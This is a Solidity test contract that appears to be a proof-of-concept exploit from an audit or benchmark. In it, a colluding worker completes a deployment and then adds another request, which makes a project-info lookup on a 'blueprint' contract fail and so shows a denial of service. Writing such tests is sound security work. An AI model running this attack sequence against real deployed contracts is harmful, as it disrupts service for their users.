// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L08_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_worker_collusion", 1);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        _victim(victim);
        _attacker(worker);

        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url);

        bytes memory data = abi.encodeWithSignature("getProjectInfo(bytes32)", projectId);
        vm.prank(victim);
        bool okBefore = _probe("getProjectInfo", address(blueprint), data);
        assertTrue(okBefore, "before probe failed");

        // Colluding worker completes the deployment.
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");

        // Attacker attempts to add more deployment requests to the same project.
        vm.prank(worker);
        try blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url) returns (bytes32) {
        } catch {}

        vm.prank(victim);
        bool okAfter = _probe("getProjectInfo", address(blueprint), data);
        assertFalse(okAfter, "DoS not demonstrated: getProjectInfo still succeeds");
    }
}
